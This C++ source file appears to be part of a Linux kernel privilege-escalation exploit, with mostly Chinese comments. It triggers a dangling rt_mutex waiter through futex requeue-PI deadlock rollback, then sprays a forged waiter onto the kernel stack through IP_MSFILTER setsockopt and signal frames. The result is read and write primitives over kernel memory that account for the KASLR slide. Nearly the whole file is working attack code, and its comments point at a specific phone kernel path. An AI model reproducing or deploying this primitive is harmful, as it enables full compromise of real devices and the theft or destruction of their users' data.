#include "prim.h"
#include <cstring>
#include <fcntl.h>
#include <unistd.h>
#include <ctime>
#include <thread>
#include <csignal>
#include <linux/futex.h>
#include <sys/resource.h>
#include "../const.h"
#include "../tools.h"
#include <sys/socket.h>
#include <netinet/in.h>
using std::cout, std::dec, std::hex, std::endl;
static std::atomic<bool> g_want_punch{false};

// multicast 载体：setsockopt(IP_MSFILTER) -> ip_mc_msfilter 的 copy_from_user
// 把 imsf_slist（128 字节）拷到内核栈 sp+0x8，覆盖悬垂 waiter。
// layout(WAITER, 8字节/qword) 编码进 4字节 slist 项：WAITER[i] -> slist[2*(WAITER_IDX+i)] 低32 + [..+1] 高32。
static void multicast_carrier() {
    int fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (fd < 0) {
        char b[64]; snprintf(b, sizeof(b), "[mc] socket errno=%d\n", errno); pstr(b); fsync(2);
        return;
    }
    unsigned char buf[4 * 4 + 32 * 4];  // struct ip_msfilter(16) + 32 源(128) = 144
    memset(buf, 0, sizeof(buf));
    buf[0] = 224; buf[1] = 0; buf[2] = 0; buf[3] = 1;  // imsf_multiaddr=224.0.0.1
    buf[4] = 1;                                        // imsf_interface=1(loopback)，绕开 ip_route_output_ports 的 ENOBUFS
    // imsf_fmode=0(MCAST_INCLUDE)
    buf[12] = 10;                                     // imsf_numsrc=10（igmp_max_msf 上限）-> 拷贝 40 字节
    unsigned char *slist = buf + 16;
    memset(slist, 0x11, 32 * 4);                       // 魔数填充
    const auto &w = WAITER;
    for (size_t i = 0; i < w.size(); i++) {
        unsigned long val = w[i];
        int si = 2 * ((int)WAITER_IDX + (int)i);
        if (si + 1 >= 32) break;
        slist[si * 4 + 0] = (unsigned char)(val);
        slist[si * 4 + 1] = (unsigned char)(val >> 8);
        slist[si * 4 + 2] = (unsigned char)(val >> 16);
        slist[si * 4 + 3] = (unsigned char)(val >> 24);
        slist[(si + 1) * 4 + 0] = (unsigned char)(val >> 32);
        slist[(si + 1) * 4 + 1] = (unsigned char)(val >> 40);
        slist[(si + 1) * 4 + 2] = (unsigned char)(val >> 48);
        slist[(si + 1) * 4 + 3] = (unsigned char)(val >> 56);
    }
    int r = setsockopt(fd, IPPROTO_IP, IP_MSFILTER, buf, sizeof(buf));
    {
        char b[80]; snprintf(b, sizeof(b), "[mc] setsockopt ret=%d errno=%d idx=%d\n", r, errno, (int)WAITER_IDX);
        pstr(b); fsync(2);
    }
    close(fd);
}
void Prim::read_link(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, int layout) {
    std::lock_guard ul(rw_mtx);
    Print print("read_p");
    //上次读的位置不用再写
    if (addr == addr_last_read && layout == layout_last_read) {
        data = get_api(n);
        return;
    }
    //新位置消耗一个槽
    write_link_no_lock(LINK_TCPMEM_DATA, addr, layout);
    data = get_api(n);
    addr_last_read = addr;
    layout_last_read = layout;
}

void Prim::read_link_direct(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, int layout) {
    std::lock_guard ul(rw_mtx);
    Print print("read_p_direct");
    // 直映射地址不加 slide；直接调 no_lock_impl，避免 write_link_direct 再锁 rw_mtx 造成自死锁
    write_link_no_lock_impl(LINK_TCPMEM_DATA, addr, layout, false);
    data = get_api(n);
}

void Prim::write_link(unsigned long addr, unsigned long val, int layout) {
    std::lock_guard lg(rw_mtx);
    write_link_no_lock_impl(addr, val, layout, true);
}

void Prim::write_link_direct(unsigned long addr, unsigned long val, int layout) {
    std::lock_guard lg(rw_mtx);
    write_link_no_lock_impl(addr, val, layout, false);
}

void Prim::write_link_no_lock(unsigned long addr, unsigned long val, int layout) {
    write_link_no_lock_impl(addr, val, layout, true);
}

void Prim::write_link_no_lock_impl(unsigned long addr, unsigned long val, int layout, bool slide_val) {
    Print print("write_p");
    pstr("[DBY] write_link enter\n");
    VICTIM = addr + kaslr_slide;
    PAYLOAD = slide_val ? (val + kaslr_slide) : val;
    if (layout == 2) PAYLOAD = 0;
    LOCK = LOCK_OVERRIDE ? LOCK_OVERRIDE : (LINK_LOCK_START + SLOT*LINK_SLOT_SIZE + kaslr_slide);
    {
        char b[192];
        snprintf(b, sizeof(b), "[DBY] LOCK=0x%lx slide=0x%lx LOCK_START=0x%lx SLOT=%lu WAKE_TASK=0x%lx\n",
                 LOCK, kaslr_slide, LINK_LOCK_START, SLOT, WAKE_TASK ? WAKE_TASK : INIT_TASK);
        pstr(b); fsync(2);
    }
    update_waiter_layout();//修改了字段，需要先更新布局
    {
        char b[160];
        snprintf(b, sizeof(b), "[DBY] layout[7](waiter->lock)=0x%lx layout=%d\n",
                 waiter_layout[layout][7], layout);
        pstr(b); fsync(2);
    }
    cout << hex;
    print("===== 写原语开始，SLOT=",std::to_string(SLOT)," VICTIM=",VICTIM," PAYLOAD=",PAYLOAD," LAYOUT=",layout);
    cout << dec;
    pstr("[DBY] before check_addr\n");
    check_addr(layout);
    pstr("[DBY] before notify\n");
    // 前 10 个 qword 是假 rt_mutex_waiter；后 52 个可由上层填充，sigreturn 时
    // 一起落到 W 内核栈上的 waiter+0x50..waiter+0x1ef，可作为受控内核内存。
    WAITER.assign(62, 0);
    for (size_t i = 0; i < waiter_layout[layout].size() && i < WAITER.size(); ++i)
        WAITER[i] = waiter_layout[layout][i];
    for (size_t i = 0; i < 52; ++i) WAITER[10 + i] = WAITER_EXTRA[i];
    //通知涂栈
    place_stack.store(true, std::memory_order_release);
    cv.notify_all(); // 唤醒 cv.wait 的 W（回退忙等为 cv.wait 后需要）
    // 由 main 投递 SIGUSR1（waiter 自投递会被 check_kill_permission 干扰）
    while (!g_want_punch.load(std::memory_order_acquire)) asm volatile("yield");
    syscall(SYS_tgkill, getpid(), w_tid, SIGUSR1);
    while (g_want_punch.load(std::memory_order_acquire)) asm volatile("yield");
    pstr("[DBY] w_done, before consumer\n");
    //此后到消费完别做其他事
    consumer(); //消费
    ++SLOT;
    pstr("[DBY] consumer returned\n");
    print("##### 写原语结束");
}

long Prim::lock_chain2_timeout(int ms) {
    return lock_pi_timeout(&f_chain2, ms);
}

void Prim::paint_custom() {
    pstr("[DBY] paint_custom enter\n");
    place_stack.store(true, std::memory_order_release);
    // W is in the PARK polling loop (not cv.wait), so no futex wake syscall.
    while (!g_want_punch.load(std::memory_order_acquire)) asm volatile("yield");
    syscall(SYS_tgkill, getpid(), w_tid, SIGUSR1);
    while (g_want_punch.load(std::memory_order_acquire)) asm volatile("yield");
    pstr("[DBY] paint_custom returned\n");
}

Prim::Prim() {
    Print print("Prim构造");
    //如果不是lock_free，会退化成锁，触发系统调用，影响利用链。可换成std::atomic_flag
    static_assert(std::atomic<bool>::is_always_lock_free);
    w = std::thread(&Prim::waiter, this);
    o = std::thread(&Prim::owner, this);
    while (!w_owns_chain || !o_owns_target) //等两线程拿到自己的锁
        asm volatile("yield");
    mysleep(100);//等形成死锁（未触发）
    //触发waiter悬垂指针
    errno = 0;
    long r = cmp_requeue_pi(&f_wait, &f_target, 0); //触发死锁并回滚
    if (r < 0 && errno != EDEADLK) {
        print("没拿到 -EDEADLK：CMP_REQUEUE_PI 返回", r, " 错误信息：", strerror(errno));
        exit(1);
    }
    print("-EDEADLK 触发成功");
    //读这个环境变量一定要在读w_door前，不然窗口会变长，DELTA无效
    if (auto p = getenv("DELTA")) {
        delay_us = std::stoi(p);//单位是微秒
        print("用户给定DELTA=",delay_us);
    }
    else if (!getenv("PAD")) {
        print("没给DELTA，默认5000微秒");
        delay_us = 5000;
    }
    else {
        print("没给DELTA，默认20微秒");
        delay_us = 20;
    }
    // NOTE: DBY's tcp_mem read-primitive setup is intentionally omitted here.
}

Prim::~Prim() {
    Print print("Prim析构");
    cleanup.store(true, std::memory_order_release);
    if (w.joinable()) w.join();
    if (o.joinable()) o.join();
    cout << dec;
    print("同次开机下次运行请设置SLOT=",SLOT);
}

void Prim::waiter() {
    Print print("W");
    w_tid = my_tid();
    lock_pi(&f_chain);
    lock_pi(&f_chain2);
    w_owns_chain = true;
    wait_requeue_pi(&f_wait, &f_target);
    auto serve_cycle = [&]() {
        place_stack.store(false, std::memory_order_release);
        if (!SKIP_CALIBRATION.load(std::memory_order_relaxed))
            setup_altstack(); // 校准 sigframe 页内偏移（最终 raw repaint 不需要）
        w_done.store(false, std::memory_order_release);
        g_want_punch.store(true, std::memory_order_release);
        for (volatile long _i = 0; _i < 300000000L && !w_done.load(std::memory_order_acquire) && !cleanup.load(std::memory_order_acquire); _i++) { }
        g_want_punch.store(false, std::memory_order_release);
    };
    while (true) {
        {
            std::unique_lock ul(cv_mtx);
            cv.wait(ul, [&]{ return place_stack.load(std::memory_order_acquire) || cleanup.load(std::memory_order_acquire); });
        }
        if (cleanup.load(std::memory_order_acquire)) break;
        serve_cycle();
        if (PARK_WAITER.load(std::memory_order_acquire)) {
            // 最终一次写原语完成后不再回 cv.wait（避免更深的内核栈帧覆盖
            // 512B payload），但仍轮询 place_stack，允许同一进程继续用写原语
            // 做读回自检；每次自检后 sigreturn 会重新涂上同一份 WAITER_EXTRA。
            while (!cleanup.load(std::memory_order_acquire)) {
                if (place_stack.load(std::memory_order_acquire)) serve_cycle();
                else asm volatile("yield");
            }
            break;
        }
    }
    //收尾，防止内核读到悬垂waiter崩溃
    unlock_pi(&f_chain2);
    unlock_pi(&f_chain);
    print("放锁收尾成功");
}

void Prim::owner() {
    Print print("O");
    // 关键修正：让 O 优先级低于 main（nice +19 → prio 139），
    // 使 main(120) 成为 W->pi_waiters 的 top waiter。
    // 源码 rtmutex.c:554 要求 top_waiter(main)==task_top_pi_waiter 才 requeue（才 rb_erase 写）。
    setpriority(PRIO_PROCESS, my_tid(), 19);
    lock_pi(&f_target);
    o_owns_target = true;
    while (!w_owns_chain)
        asm volatile("yield");
    errno = 0;
    long r_chain = lock_pi(&f_chain);
    {
        char buf[64];
        snprintf(buf, sizeof(buf), "[DBY] O lock_pi(f_chain) ret=%ld errno=%d\n", r_chain, errno);
        pstr(buf);
    }
    {
        std::unique_lock ul(cv_mtx);
        cv.wait(ul, [&]{return cleanup.load(std::memory_order_acquire);});
        ul.unlock();
    }
    //收尾，防止内核读到悬垂waiter崩溃
    unlock_pi(&f_chain);
    unlock_pi(&f_target);
    print("放锁收尾成功");
}

void Prim::consumer() {
    // main 保持默认 nice=0(prio 120)，由 O 降优先级来保证 main 是 top waiter。
    //此后到消费完别做其他事
    if (delay_us > 0) {
        auto until = rdcnt() + delay_us * (frq / 1000'000UL);
        while (rdcnt() < until) {
            asm volatile("yield");
        }
    }
    // 对齐 ghostlock Note20U block 路径：futex_lock_pi(f_chain2) 阻塞到 W 拥有的锁 ->
    // task_blocks_on_rt_mutex -> rt_mutex_adjust_prio_chain(W) -> rb_erase(擦悬垂假 waiter)。
    // 写原语在阻塞期间同步发生；带 timeout 让 consumer 写完能返回（不永久阻塞）。
    errno = 0;
    long sr = lock_chain2_timeout(1000);
    w_done = false; // 每次消费重新涂栈
    Print print("consumer");
    print("futex_lock_pi 返回=", sr, " errno=", errno);
}

#include <sys/syscall.h>
